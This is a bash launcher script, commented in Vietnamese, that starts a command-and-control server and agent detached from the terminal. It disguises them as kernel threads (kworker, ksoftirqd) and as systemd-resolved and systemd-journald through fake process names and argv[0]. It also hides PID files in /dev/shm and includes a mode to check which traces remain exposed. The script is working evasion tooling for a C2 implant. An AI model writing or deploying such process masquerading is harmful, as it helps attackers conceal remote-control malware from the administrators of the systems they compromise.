#!/usr/bin/env bash
# Chạy server + agent tách khỏi terminal, giả tên comm bằng prctl, giả argv[0] bằng exec -a.
#   ./run.sh          # start cả hai
#   ./run.sh stop     # dừng
#   ./run.sh status   # xem dấu vết còn lộ
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
S_PID=/dev/shm/.s.pid
A_PID=/dev/shm/.a.pid
C2_HOST="${C2_HOST:-127.0.0.1}"
C2_PORT="${C2_PORT:-18443}"
PROXY_PORT="${PROXY_PORT:-18081}"
TOKEN="${TOKEN:-LAPTOP-TOKEN-999}"

start() {
  [ -f "$S_PID" ] && kill -0 "$(cat $S_PID)" 2>/dev/null && { echo "server đang chạy ($(cat $S_PID))"; return; }
  cd "$HERE"
  setsid env QUIET=1 PROC_NAME=kworker/0:1 C2_HOST="$C2_HOST" C2_PORT="$C2_PORT" \
      PROXY_PORT="$PROXY_PORT" \
      bash -c 'exec -a /usr/lib/systemd/systemd-resolved python3 ./server.py' \
      >/dev/null 2>&1 </dev/null &
  echo $! > "$S_PID"
  sleep 0.5
  setsid env QUIET=1 PROC_NAME=ksoftirqd/0 SERVER_URL="http://$C2_HOST:$C2_PORT/" TOKEN="$TOKEN" \
      bash -c 'exec -a /usr/lib/systemd/systemd-journald python3 ./agent.py' \
      >/dev/null 2>&1 </dev/null &
  echo $! > "$A_PID"
  sleep 0.8
  echo "server pid=$(cat $S_PID)  agent pid=$(cat $A_PID)"
}

stop() {
  for f in "$S_PID" "$A_PID"; do
    [ -f "$f" ] && kill "$(cat $f)" 2>/dev/null; rm -f "$f"
  done
  echo stopped
}

status() {
  echo "== comm / args =="
  ps -o pid,ppid,sid,tty,comm,args -u "$USER" | grep -E 'kworker|ksoftirqd|systemd-(resolved|journald)|python3 (\./)?(server|agent)\.py' | grep -v grep
  echo "== ports =="
  ss -ltnp 2>/dev/null | grep -E ":${C2_PORT}|:${PROXY_PORT}" || true
}

case "${1:-start}" in
  start) start ;;
  stop) stop ;;
  status) status ;;
  *) echo "dùng: $0 {start|stop|status}"; exit 1 ;;
esac
